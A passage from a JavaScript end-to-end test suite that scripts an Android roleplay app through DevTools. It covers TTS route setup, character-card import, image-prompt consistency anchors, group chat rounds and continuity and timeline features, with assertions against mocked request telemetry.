            () => document.querySelector('[data-testid="settings-go-workshop-compass"]'),
            8000,
            'settings-go-workshop-compass',
          );
          compassBtn.click();
          await waitFor(
            () => document.querySelector('[data-testid="route-kind-tts"]'),
            8000,
            'route-kind-tts',
          );
          document.querySelector('[data-testid="route-kind-tts"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="tts-settings-card"]'),
            6000,
            'tts-settings-card',
          );
          document.querySelector('[data-testid="route-add"]')?.click();
          const labelInput = await waitFor(
            () => document.querySelector('[data-testid="input-route-label"]'),
            6000,
            'input-route-label',
          );
          setVal(labelInput, '原生语音 API');
          const urlInput = document.querySelector('[data-testid="input-endpoint-url"]');
          setVal(urlInput, ${JSON.stringify(lanBaseUrl)});
          await sleep(180);
          const approveBox = await waitFor(
            () => document.querySelector('[data-testid="checkbox-approve-cleartext"]'),
            5000,
            'checkbox-approve-cleartext',
          );
          if (!approveBox.checked) {
            approveBox.click();
            await sleep(120);
          }
          const keyInput = document.querySelector('input[type="password"]');
          if (keyInput) setVal(keyInput, 'sk-android12-tts-7c');
          const modelInput = document.querySelector('[data-testid="input-model-name"]');
          if (modelInput) setVal(modelInput, 'gpt-4o-mini-tts');
          await sleep(120);
          const targetPreview =
            document.querySelector('[data-testid="route-target"]')?.textContent?.trim() || '';
          document.querySelector('[data-testid="btn-save-route"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="model-route-item"]'),
            8000,
            'saved tts model route item',
          );

          // Select voice nova + bind 林晚 -> shimmer + Audition
          document.querySelector('[data-testid="tts-voice-chip-nova"]')?.click();
          await sleep(80);
          const castNameEl = document.querySelector('[data-testid="input-tts-cast-name"]');
          const castVoiceEl = document.querySelector('[data-testid="input-tts-cast-voice"]');
          if (castNameEl) setVal(castNameEl, '林晚');
          if (castVoiceEl) setVal(castVoiceEl, 'shimmer');
          await sleep(80);
          document.querySelector('[data-testid="btn-add-cast-voice"]')?.click();
          await waitFor(
            () => document.querySelectorAll('[data-testid="tts-cast-voice-row"]').length >= 1,
            6000,
            'tts-cast-voice-row',
          );

          document.querySelector('[data-testid="btn-tts-audition"]')?.click();
          const statusNote = await waitFor(
            () => {
              const el = document.querySelector('[data-testid="tts-status-note"]');
              const txt = el?.textContent?.trim() || '';
              return txt.includes('试听已合成') ? txt : null;
            },
            15000,
            'tts audition synthesized receipt',
          );

          return { targetPreview, statusNote };
        })()`);

        assert.ok(
          ttsSetup.targetPreview.includes('/v1/audio/speech'),
          `Unexpected TTS target URL preview: ${ttsSetup.targetPreview}`,
        );
        assert.ok(
          telemetry.ttsHits >= ttsBefore7C + 1,
          `Expected real Java Base64 /v1/audio/speech hit, got ${telemetry.ttsHits}`,
        );
        assert.equal(
          telemetry.ttsAuthHeaders.at(-1),
          'Bearer sk-android12-tts-7c',
          `Unexpected TTS KeyStore Authorization header: ${telemetry.ttsAuthHeaders.at(-1)}`,
        );
        assert.equal(
          telemetry.ttsBodies.at(-1)?.voice,
          'nova',
          `Expected audition voice nova, got ${telemetry.ttsBodies.at(-1)?.voice}`,
        );
        captureAndroidScreen('33a-stage7c-tts-route.png');

        // 2. Import card with inline `[img: ...]` tag, launch, add present cast 林晚 & 沈青, configure layered anti-face-swap anchors & guofeng-ink style
        const cardWithImgTagJson = JSON.stringify({
          spec: 'chara_card_v2',
          spec_version: '2.0',
          data: {
            name: '林晚',
            description: '旧港茶楼的夜客。',
            personality: '清冷警觉。',
            scenario: '雨夜茶楼二层',
            first_mes:
              '窗外细雨如丝，茶烟袅袅升起。\n\n[img: 林晚换上夜行衣在茶楼安静饮茶，雨夜烛火映照窗棂]\n\n她微微抬眸，示意你在对面落座。',
            alternate_greetings: [],
          },
        });

        const anchorSetup = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };
          const tap = async (testId) => {
            const el = await waitFor(() => {
              const node = document.querySelector('[data-testid="' + testId + '"]');
              return node && !node.disabled && node.getClientRects().length ? node : null;
            }, 10000, 'enabled ' + testId);
            el.scrollIntoView({ block: 'nearest', inline: 'nearest' });
            el.click();
            await sleep(80);
            return el;
          };
          const closeSheet = async () => {
            await tap('btn-close-sheet');
            await waitFor(() => !document.querySelector('[data-testid="btn-close-sheet"]'), 6000, 'sheet closed');
          };
          const setVal = (el, val) => {
            const proto =
              el.tagName === 'TEXTAREA'
                ? window.HTMLTextAreaElement.prototype
                : el.tagName === 'SELECT'
                  ? window.HTMLSelectElement.prototype
                  : window.HTMLInputElement.prototype;
            const setter = Object.getOwnPropertyDescriptor(proto, 'value')?.set;
            if (setter) setter.call(el, val);
            else el.value = val;
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
          };

          // Import card via Workshop list view
          document.querySelector('[data-testid="tab-tavern"]')?.click();
          await sleep(220);
          const listBtn = await waitFor(
            () => document.querySelector('[data-testid="workshop-view-list"]'),
            8000,
            'workshop-view-list',
          );
          if (listBtn.getAttribute('aria-pressed') !== 'true') {
            listBtn.click();
            await sleep(200);
          }
          const cardInput = await waitFor(
            () => document.querySelector('[data-testid="input-import-card"]'),
            8000,
            'input-import-card',
          );
          const dt = new DataTransfer();
          dt.items.add(
            new File([${JSON.stringify(cardWithImgTagJson)}], 'stage7c-linwan-imgtag.json', {
              type: 'application/json',
            }),
          );
          cardInput.files = dt.files;
          cardInput.dispatchEvent(new Event('change', { bubbles: true }));
          await waitFor(
            () => document.body.innerText.includes('林晚'),
            10000,
            'imported 林晚 card',
          );

          // Launch card in Theater
          document.querySelector('[data-testid="tab-theater"]')?.click();
          await sleep(220);
          const backLobby = document.querySelector('[data-testid="btn-theater-back-lobby"]');
          if (backLobby && backLobby.getClientRects().length) {
            backLobby.click();
            await sleep(200);
          }
          await tap('btn-lobby-start-card');
          const cardItem = await waitFor(
            () =>
              Array.from(document.querySelectorAll('[data-testid="picker-card-item"]')).find((el) =>
                el.textContent?.includes('林晚'),
              ),
            8000,
            'picker-card-item 林晚',
          );
          cardItem.click();
          await waitFor(
            () => document.querySelector('[data-testid="inline-img-tag-card"]'),
            10000,
            'inline-img-tag-card',
          );
          const rawImgTagLeaked = (document.querySelector('.ub-prose')?.textContent || '').includes('[img:');

          // Add two present cast members (林晚, 沈青); wait until menu button is enabled after draft hydration
          await tap('btn-open-theater-drawer');
          await tap('drawer-tab-cast');
          await sleep(160);
          for (const memberName of ['林晚', '沈青']) {
            await tap('btn-new-cast');
            const nameInput = await waitFor(
              () => document.querySelector('[data-testid="input-cast-name"]'),
              5000,
              'input-cast-name',
            );
            setVal(nameInput, memberName);
            await sleep(80);
            await tap('btn-add-cast');
            await sleep(160);
          }
          await waitFor(
            () => document.querySelectorAll('[data-testid="cast-dossier-item"]').length >= 2,
            6000,
            '2 cast dossier items',
          );
          await closeSheet();
          await sleep(180);

          // Open Visual Anchor Sheet via Theater Drawer
          await tap('btn-open-theater-drawer');
          await tap('drawer-tab-visualAnchor');
          await waitFor(
            () => document.querySelector('[data-testid="visual-anchor-sheet"]'),
            6000,
            'visual-anchor-sheet',
          );

          const genreSel = document.querySelector('[data-testid="select-world-visual-genre"]');
          if (genreSel) setVal(genreSel, 'mystery');
          const worldInput = document.querySelector('[data-testid="input-custom-world-tokens"]');
          if (worldInput) setVal(worldInput, '青石雨巷与昏黄煤油提灯');
          await tap('style-preset-guofeng-ink');
          await sleep(100);

          // Switch to Layered Anti-Face-Swap Character Anchors tab
          await tap('visual-tab-characters');
          const linCard = await waitFor(
            () => document.querySelector('[data-testid="visual-sheet-card"][data-sheet-name="林晚"]'),
            6000,
            'visual-sheet-card 林晚',
          );
          const appArea = linCard.querySelector('textarea');
          const outfitIn = linCard.querySelector('input.ub-input[data-testid^="sheet-outfit-"]');
          const weaponIn = linCard.querySelector('input.ub-input[data-testid^="sheet-weapon-"]');
          if (appArea) setVal(appArea, '冷白肤色，高束墨发配银簪，左眉尾一道细浅疤痕');
          if (outfitIn) setVal(outfitIn, '素青交领长衫');
          if (weaponIn) setVal(weaponIn, '三尺秋水长剑');
          const testSceneIn = document.querySelector('[data-testid="input-visual-test-scene"]');
          if (testSceneIn) setVal(testSceneIn, '林晚换上夜行衣在茶楼安静饮茶');
          await sleep(160);

          const testOutput =
            document.querySelector('[data-testid="visual-test-output"]')?.textContent || '';
          await tap('btn-save-visual-anchors');
          await waitFor(
            () =>
              (document.querySelector('[data-testid="visual-anchor-notice"]')?.textContent || '').includes(
                '已保存',
              ),
            6000,
            'visual anchors saved notice',
          );

          return { rawImgTagLeaked, testOutput };
        })()`);

        assert.equal(anchorSetup.rawImgTagLeaked, false, 'Raw [img: ...] tag leaked into rendered prose');
        assert.ok(
          anchorSetup.testOutput.includes('左眉尾一道细浅疤痕'),
          `Live anti-face-swap preview missing identity scar: ${anchorSetup.testOutput}`,
        );
        assert.ok(
          !anchorSetup.testOutput.includes('素青交领长衫') &&
            !anchorSetup.testOutput.includes('三尺秋水长剑'),
          `Live preview failed to yield old outfit/weapon in teahouse disguise: ${anchorSetup.testOutput}`,
        );
        captureAndroidScreen('33b-stage7c-visual-anchors.png');

        // 3. Shoot from inline [img:] tag -> verify layered prompt -> 6-mode Directed Retake + style swap -> per-turn TTS -> Group Round 2-speaker chain
        const shootAndGroup = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 20000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };
          const tap = async (testId) => {
            const el = await waitFor(() => {
              const node = document.querySelector('[data-testid="' + testId + '"]');
              return node && !node.disabled && node.getClientRects().length ? node : null;
            }, 10000, 'enabled ' + testId);
            el.scrollIntoView({ block: 'nearest', inline: 'nearest' });
            el.click();
            await sleep(80);
            return el;
          };

          // Close visual anchor sheet
          await tap('btn-close-sheet');
          await waitFor(() => !document.querySelector('[data-testid="btn-close-sheet"]'), 6000, 'sheet closed');
          await sleep(180);

          // Click inline [img:] tag shoot CTA
          await tap('btn-shoot-inline-img-tag');
          await waitFor(
            () => document.querySelector('[data-testid="cinema-shoot-panel"]'),
            6000,
            'cinema-shoot-panel',
          );
          const badgesText =
            document.querySelector('[data-testid="cinema-consistency-badges"]')?.textContent || '';
          await tap('btn-shoot');
          await waitFor(
            () => document.querySelector('[data-testid="turn-cinema-shot"] img')?.naturalWidth > 0,
            30000,
            'turn-cinema-shot rendered',
          );
          return { badgesText };
        })()`);

        assert.ok(
          shootAndGroup.badgesText.includes('防换脸锁定：林晚') &&
            shootAndGroup.badgesText.includes('装束随剧情：林晚'),
          `Missing expected consistency badges: ${shootAndGroup.badgesText}`,
        );
        assert.equal(telemetry.imageHits, imagesBefore7C + 1, 'Expected first inline-tag image generation call');
        const firstShotPrompt = telemetry.lastImagePrompt;
        assert.ok(
          firstShotPrompt.includes('左眉尾一道细浅疤痕') &&
            firstShotPrompt.includes('东方新中式水墨丹青') &&
            !firstShotPrompt.includes('三尺秋水长剑'),
          `First inline-tag prompt violated layered consistency/style: ${firstShotPrompt}`,
        );

        // Directed Retake (correctIdentity + clean style swap to cinematic-live)
        const retakeRes = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 25000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };
          const tap = async (testId) => {
            const el = await waitFor(() => {
              const node = document.querySelector('[data-testid="' + testId + '"]');
              return node && !node.disabled && node.getClientRects().length ? node : null;
            }, 10000, 'enabled ' + testId);
            el.scrollIntoView({ block: 'nearest', inline: 'nearest' });
            el.click();
            await sleep(80);
            return el;
          };
          await tap('btn-retake-shot');
          await waitFor(
            () => document.querySelector('[data-testid="cinema-retake-directed-panel"]'),
            6000,
            'cinema-retake-directed-panel',
          );
          await tap('retake-action-correctIdentity');
          await tap('retake-style-chip-cinematic-live');
          await sleep(100);
          await tap('btn-shoot');
          const versionText = await waitFor(
            () => {
              const txt = document.querySelector('[data-testid="shot-version"]')?.textContent || '';
              return txt.includes('第 2 版') ? txt : null;
            },
            30000,
            'shot version 2',
          );

          // Trigger per-turn custom TTS button (bound voice shimmer for 林晚)
          await tap('btn-turn-tts');
          return { versionText };
        })()`);

        {
          const ttsWaitEnd = Date.now() + 12000;
          while (telemetry.ttsHits < ttsBefore7C + 2 && Date.now() < ttsWaitEnd) {
            await new Promise((r) => setTimeout(r, 120));
          }
        }

        assert.ok(retakeRes.versionText.includes('第 2 版'), `Retake version mismatch: ${retakeRes.versionText}`);
        assert.equal(telemetry.imageHits, imagesBefore7C + 2, 'Expected second directed retake image call');
        const retakePrompt = telemetry.lastImagePrompt;
        assert.ok(
          retakePrompt.includes('院线电影分镜剧照') &&
            retakePrompt.includes('强制防换脸辨识核校准') &&
            !retakePrompt.includes('东方新中式水墨丹青'),
          `Directed retake prompt failed clean style swap or identity lock: ${retakePrompt}`,
        );
        assert.ok(telemetry.ttsHits >= ttsBefore7C + 2, 'Expected per-turn custom TTS API hit');
        assert.equal(
          telemetry.ttsBodies.at(-1)?.voice,
          'shimmer',
          `Expected per-character bound voice shimmer for 林晚, got ${telemetry.ttsBodies.at(-1)?.voice}`,
        );
        assert.ok(
          String(telemetry.ttsBodies.at(-1)?.input || '').includes('窗外细雨如丝') &&
            !String(telemetry.ttsBodies.at(-1)?.input || '').includes('[img:'),
          'Per-turn TTS input failed to strip [img: ...] tag',
        );
        captureAndroidScreen('33c-stage7c-stage-imgtag-shot-tts.png');

        // Multi-Cast Group Round Scheduler (2-speaker sequential round, single user turn consumed once)
        const groupRoundRes = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 20000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };
          const setVal = (el, val) => {
            const proto = window.HTMLTextAreaElement.prototype;
            const setter = Object.getOwnPropertyDescriptor(proto, 'value')?.set;
            if (setter) setter.call(el, val);
            else el.value = val;
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
          };

          const composer = await waitFor(
            () => document.querySelector('[data-testid="input-theater-action"]'),
            6000,
            'input-theater-action',
          );
          setVal(composer, '我推开木门坐到桌前，问二人今夜有何打算。');
          await sleep(100);
          if (!document.querySelector('[data-testid="btn-open-group-round"]')) {
            document.querySelector('[data-testid="btn-open-theater-drawer"]')?.click();
            await waitFor(
              () => document.querySelector('[data-testid="drawer-tab-mode"]'),
              5000,
              'drawer-tab-mode',
            );
            document.querySelector('[data-testid="drawer-tab-mode"]')?.click();
            const grpToggle = await waitFor(
              () =>
                document.querySelector('[data-testid="toggle-group-chat-mode"] input[type="checkbox"]') ||
                document.querySelector('[data-testid="toggle-group-chat-mode"]'),
              5000,
              'toggle-group-chat-mode',
            );
            if (!grpToggle.checked) {
              grpToggle.scrollIntoView({ block: 'center' });
              grpToggle.click();
              await sleep(150);
            }
            document.querySelector('[data-testid="btn-close-sheet"]')?.click();
            await waitFor(
              () => document.querySelector('[data-testid="btn-open-group-round"]'),
              5000,
              'btn-open-group-round',
            );
          }
          document.querySelector('[data-testid="btn-open-group-round"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="group-round-sheet"]'),
            6000,
            'group-round-sheet',
          );
          document.querySelector('[data-testid="btn-start-group-round"]')?.click();

          // Dismiss any auto Fate Dice modal if opened
          const waitBanner = await waitFor(
            () => {
              const diceClose = document.querySelector('[data-testid="btn-dice-close"]');
              if (diceClose) diceClose.click();
              const banner = document.querySelector('[data-testid="group-round-banner"]');
              return banner && (banner.textContent || '').includes('下一位：沈青') ? banner : null;
            },
            20000,
            'group-round-banner next 沈青',
          );
          const bannerText = waitBanner.textContent?.trim() || '';
          document.querySelector('[data-testid="btn-group-round-next"]')?.click();
          await waitFor(
            () => {
              const diceClose = document.querySelector('[data-testid="btn-dice-close"]');
              if (diceClose) diceClose.click();
              return !document.querySelector('[data-testid="group-round-banner"]');
            },
            20000,
            'group round completed',
          );
          const turns = Array.from(document.querySelectorAll('[data-testid="theater-turn"]')).map(
            (el) => el.textContent || '',
          );
          return { bannerText, turnCount: turns.length, joined: turns.join(' | ') };
        })()`);

        assert.equal(groupRoundRes.turnCount, 4, `Expected 4 turns (opening + 1 user + 林晚 + 沈青), got ${groupRoundRes.turnCount}`);
        assert.ok(
          groupRoundRes.joined.includes('林晚轻叩茶盏') && groupRoundRes.joined.includes('沈青展开怀中密笺'),
          `Group round replies missing expected speakers: ${groupRoundRes.joined}`,
        );
        assert.equal(telemetry.chatHits, chatsBefore7C + 2, 'Group round must send exactly 2 chat requests');

        return `ttsBase64+KeyStore(nova+shimmer)=OK, layeredAntiFaceSwap=OK, imgTagShoot+6ModeRetake(v2)=OK, groupRound(4turns/2calls)=OK`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 34: Stage 7D — Continuity Contradiction Guard, Canon Timeline Sandbox & Refined Thought Stream
    // -----------------------------------------------------------------------
    await runCase(
      '34. Stage 7D: Continuity Contradiction Guard, Canon Timeline Sandbox & Refined Thought Stream',
      async () => {
        const chatsBefore7D = telemetry.chatHits;
        const chroniclerBefore7D = telemetry.chroniclerHits;

        // 1. Import a preset HTML thought-panel display regex script via Tavern Workshop -> List -> Regex
        const setup7D = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 15000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };
          const tap = async (testId) => {
            const el = await waitFor(() => {
              const node = document.querySelector('[data-testid="' + testId + '"]');
              return node && !node.disabled && node.getClientRects().length ? node : null;
            }, 10000, 'enabled ' + testId);
            el.scrollIntoView({ block: 'nearest', inline: 'nearest' });
            el.click();
            await sleep(80);
            return el;
          };
          const setVal = (el, val) => {
            const proto = el.tagName === 'TEXTAREA'
              ? window.HTMLTextAreaElement.prototype
              : el.tagName === 'SELECT'
                ? window.HTMLSelectElement.prototype
                : window.HTMLInputElement.prototype;
            const setter = Object.getOwnPropertyDescriptor(proto, 'value')?.set;
            if (setter) setter.call(el, val);
            else el.value = val;
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
          };
          const closeSheet = async () => {
            const closeBtn = document.querySelector('[data-testid="btn-close-sheet"]');
            if (closeBtn) {
              closeBtn.click();
              await waitFor(() => !document.querySelector('[data-testid="btn-close-sheet"]'), 6000, 'sheet closed');
              await sleep(160);
            }
          };

          // Ensure we can see bottom Dock -> Tavern Workshop -> Regex
          const backLobby = document.querySelector('[data-testid="btn-theater-back-lobby"]');
          if (backLobby && backLobby.getClientRects().length) {
            backLobby.click();
            await sleep(240);
          }
          await tap('tab-tavern');
          await sleep(220);
          const listToggle = document.querySelector('[data-testid="workshop-view-list"]');
          if (listToggle && listToggle.getAttribute('aria-pressed') !== 'true') {
            listToggle.click();
            await sleep(180);
          }
          await tap('workshop-regex');
          await sleep(180);

          const rxInput = await waitFor(
            () => document.querySelector('[data-testid="input-import-regex"]'),
            8000,
            'input-import-regex',
          );
          const rxPayload = [
            {
              id: 'rx_7d_emu_thought',
              scriptName: '7D 预设思考面板',
              findRegex: '/<think>([\\\\s\\\\S]*?)<\\\\/think>/gi',
              replaceString: '<div style="font-family:serif;padding:10px;border-left:3px solid #1f6b57;"><strong>内心推演档案</strong><p>$1</p></div>',
              trimStrings: [],
              placement: [2],
              disabled: false,
              markdownOnly: true,
              promptOnly: false,
              runOnEdit: false,
              substituteRegex: 0,
              minDepth: null,
              maxDepth: null,
            },
          ];
          const dt = new DataTransfer();
          dt.items.add(new File([JSON.stringify(rxPayload)], 'rx-7d.json', { type: 'application/json' }));
          rxInput.files = dt.files;
          rxInput.dispatchEvent(new Event('change', { bubbles: true }));
          await waitFor(
            () => (document.body.textContent || '').includes('7D 预设思考面板'),
            8000,
            '7D regex imported',
          );

          // Open Bookshelf -> open TXT book 青石夜录 -> enter Theater with canon handoff
          await tap('tab-bookshelf');
          await sleep(250);
          const bookBtn = await waitFor(() => {
            const cards = Array.from(document.querySelectorAll('[data-testid="book-card"]'));
            const txtCard = cards.find((c) => (c.textContent || '').includes('青石夜录')) || cards[0];
            return txtCard?.querySelector('[data-testid="btn-open-book"]') || null;
          }, 10000, '青石夜录 book card');
          bookBtn.click();
          await tap('btn-toggle-reader-hud');
          await sleep(250);
          const handoffBtn = await waitFor(
            () => Array.from(document.querySelectorAll('button')).find((b) => (b.textContent || '').includes('从此处入戏') && b.getClientRects().length),
            8000,
            '从此处入戏 button',
          );
          handoffBtn.click();
          await waitFor(
            () => document.querySelector('[data-testid="input-theater-action"]'),
            10000,
            'theater composer after 7D handoff',
          );
          await sleep(220);

          // Open Continuity Ledger via Floating Bookmark Orb -> enable auto AI chronicler, register locked fact & State Anchor
          await tap('theater-floating-orb');
          await tap('orb-action-continuity');
          await waitFor(
            () => document.querySelector('[data-testid="continuity-ledger-sheet"]'),
            6000,
            'continuity-ledger-sheet',
          );
          const autoChron = await waitFor(
            () => document.querySelector('[data-testid="toggle-auto-chronicler"]'),
            6000,
            'toggle-auto-chronicler',
          );
          if (!autoChron.checked) {
            autoChron.click();
            await sleep(160);
          }
          await tap('btn-toggle-add-fact');
          setVal(document.querySelector('[data-testid="input-continuity-subject"]'), '青铜古镜');
          setVal(document.querySelector('[data-testid="input-continuity-detail"]'), '已在城西渡口彻底碎裂（不可逆）');
          await tap('btn-add-continuity-fact');
          await waitFor(
            () => document.querySelectorAll('[data-testid="continuity-fact-item"]').length >= 1,
            6000,
            'continuity fact added',
          );

          await tap('continuity-tab-anchor');
          setVal(document.querySelector('[data-testid="input-anchor-time"]'), '三更细雨夜');
          setVal(document.querySelector('[data-testid="input-anchor-location"]'), '旧港茶楼二层');
          setVal(document.querySelector('[data-testid="input-anchor-present"]'), '林晚、沈青');
          setVal(document.querySelector('[data-testid="input-anchor-items"]'), '染血密笺、铜钥匙');
          await tap('btn-save-state-anchor');
          await waitFor(
            () => (document.querySelector('[data-testid="continuity-ledger-notice"]')?.textContent || '').includes('人工修订项已自动保护'),
            6000,
            'state anchor saved',
          );
          await closeSheet();

          // Open Canon Timeline Sandbox via Floating Bookmark Orb -> configure horizon, causes, events & offstage thread
          await tap('theater-floating-orb');
          await tap('orb-action-canon-timeline');
          await waitFor(
            () => document.querySelector('[data-testid="canon-timeline-sheet"]'),
            6000,
            'canon-timeline-sheet',
          );
          await tap('timeline-tab-sandbox');
          setVal(document.querySelector('[data-testid="select-player-agency"]'), 'playerOnly');
          setVal(document.querySelector('[data-testid="select-horizon-pace"]'), 'active');
          await tap('btn-horizon-forward');
          setVal(document.querySelector('[data-testid="input-altered-causes"]'), '主角提前截获密笺，林晚未赴渡口死局');
          setVal(document.querySelector('[data-testid="input-divergence-level"]'), '15');
          setVal(document.querySelector('[data-testid="input-forbidden-events"]'), '渡口伏击灭门旧桥段');

          await tap('timeline-tab-events');
          await tap('btn-add-canon-event');
          setVal(document.querySelector('[data-testid="input-event-chapter"]'), '第三章 · 渡口易手');
          setVal(document.querySelector('[data-testid="input-event-summary"]'), '青铜古镜在渡口易手');
          await tap('event-status-averted');
          setVal(document.querySelector('[data-testid="input-event-note"]'), '古镜已碎，前提破坏');

          await tap('btn-add-offstage-thread');
          setVal(document.querySelector('[data-testid="input-thread-actor"]'), '陈掌柜');
          setVal(document.querySelector('[data-testid="input-thread-goal"]'), '三更前送出假账本');
          setVal(document.querySelector('[data-testid="input-thread-progress"]'), '已雇好城南快马');
          setVal(document.querySelector('[data-testid="input-thread-reveal"]'), '茶楼跑堂的醉话');

          await tap('btn-save-canon-timeline');
          await waitFor(
            () => (document.querySelector('[data-testid="canon-timeline-notice"]')?.textContent || '').includes('已保存'),
            6000,
            'canon timeline saved',
          );
          return { ok: true };
        })()`);

        assert.equal(setup7D.ok, true, 'Stage 7D setup failed');
        captureAndroidScreen('34a-stage7d-canon-timeline.png');

        // 2. Send TRIGGER_7D_THOUGHT_AND_CONFLICT -> verify prompt blocks, thought card lazy panel, inline thought, and contradiction guard
        const streamRes = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 20000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };
          const tap = async (testId) => {
            const el = await waitFor(() => {
              const node = document.querySelector('[data-testid="' + testId + '"]');
              return node && !node.disabled && node.getClientRects().length ? node : null;
            }, 10000, 'enabled ' + testId);
            el.scrollIntoView({ block: 'nearest', inline: 'nearest' });
            el.click();
            await sleep(80);
            return el;
          };
          const setVal = (el, val) => {
            const setter = Object.getOwnPropertyDescriptor(window.HTMLTextAreaElement.prototype, 'value')?.set;
            if (setter) setter.call(el, val);
            else el.value = val;
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
          };

          const closeBtn = document.querySelector('[data-testid="btn-close-sheet"]');
          if (closeBtn) {
            closeBtn.click();
            await waitFor(() => !document.querySelector('[data-testid="btn-close-sheet"]'), 6000, 'sheet closed');
            await sleep(160);
          }

          const composer = await waitFor(
            () => document.querySelector('[data-testid="input-theater-action"]'),
            6000,
            'input-theater-action',
          );
          setVal(composer, 'TRIGGER_7D_THOUGHT_AND_CONFLICT');
          await tap('btn-send-action');

          await waitFor(() => {
            const diceClose = document.querySelector('[data-testid="btn-dice-close"]');
            if (diceClose) diceClose.click();
            return document.querySelector('[data-testid="turn-thought-card"]');
          }, 25000, 'turn-thought-card');
          await sleep(300);

          const proseList = Array.from(document.querySelectorAll('.ub-prose'));
          const lastProse = proseList.at(-1)?.textContent || '';
          const inlineThoughtText =
            document.querySelector('[data-testid="inline-inner-thought"]')?.textContent || '';
          const initiallyCollapsed = !document.querySelector('[data-testid="turn-thought-body"]');
          const lazyIframeBeforeOpen = document.querySelectorAll('[data-testid="sandboxed-html-card"]').length;

          await tap('btn-toggle-thought-card');
          const thoughtBodyText = (
            await waitFor(() => document.querySelector('[data-testid="turn-thought-body"]'), 5000, 'turn-thought-body')
          ).textContent || '';
          const lazyIframeBeforeSecond = document.querySelectorAll('[data-testid="sandboxed-html-card"]').length;

          await tap('btn-toggle-preset-thought-panel');
          await waitFor(
            () => document.querySelectorAll('[data-testid="sandboxed-html-card"]').length === 1,
            6000,
            'lazy preset thought panel iframe mounted',
          );
          const lazyIframeAfterSecond = document.querySelectorAll('[data-testid="sandboxed-html-card"]').length;

          return {
            lastProse,
            inlineThoughtText,
            initiallyCollapsed,
            lazyIframeBeforeOpen,
            lazyIframeBeforeSecond,
            lazyIframeAfterSecond,
            thoughtBodyText,
          };
        })()`);

        assert.equal(telemetry.chatHits, chatsBefore7D + 1, 'Expected 1 chat request for Stage 7D');
        assert.ok(
          telemetry.lastChatPrompt.includes('已在城西渡口彻底碎裂') &&
            telemetry.lastChatPrompt.includes('主角提前截获密笺') &&
            telemetry.lastChatPrompt.includes('陈掌柜的目标是三更前送出假账本') &&
            telemetry.lastChatPrompt.includes('剥壳留核'),
          `Outgoing 7D prompt missing Continuity/CanonTimeline/Horizon blocks: ${telemetry.lastChatPrompt.slice(0, 600)}`,
        );
        assert.ok(
          !telemetry.lastChatPrompt.includes('<UB_MEMORY_V1>'),
          'Main AI prompt must NOT include <UB_MEMORY_V1> output protocol instructions',
        );
        {
          const chronWaitEnd = Date.now() + 12000;
          while (telemetry.chroniclerHits < chroniclerBefore7D + 1 && Date.now() < chronWaitEnd) {
            await new Promise((r) => setTimeout(r, 120));
          }
        }
        assert.ok(
          telemetry.chroniclerHits >= chroniclerBefore7D + 1,
          `Expected background AI Story Chronicler to run on summary model, hits=${telemetry.chroniclerHits}`,
        );
        assert.equal(streamRes.initiallyCollapsed, true, 'Thought card must start collapsed (no scroll jump)');
        assert.equal(streamRes.lazyIframeBeforeOpen, 0, 'Preset thought iframe must stay unmounted while collapsed');
        assert.equal(streamRes.lazyIframeBeforeSecond, 0, 'Preset thought iframe must stay unmounted before second disclosure');
        assert.equal(streamRes.lazyIframeAfterSecond, 1, 'Preset thought iframe failed to mount on second disclosure');
        assert.ok(
          !streamRes.lastProse.includes('<thought_process>') && !streamRes.lastProse.includes('<thought>'),
          `Raw thought tag leaked into visible prose: ${streamRes.lastProse}`,
        );
        assert.ok(
          streamRes.inlineThoughtText.includes('此人早有防备'),
          `Inline inner thought missing: ${streamRes.inlineThoughtText}`,
        );
        assert.ok(
          streamRes.thoughtBodyText.includes('原生深度思考') &&
            streamRes.thoughtBodyText.includes('林晚暗中戒备窗外脚步声'),
          `Thought card missing merged native+tag reasoning: ${streamRes.thoughtBodyText}`,
        );
        captureAndroidScreen('34b-stage7d-stage-thought-expanded.png');

        // 3. Verify Contradiction Guard caught the conflicting fact -> capture screenshot -> resolve keep-existing
        const conflictRes = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
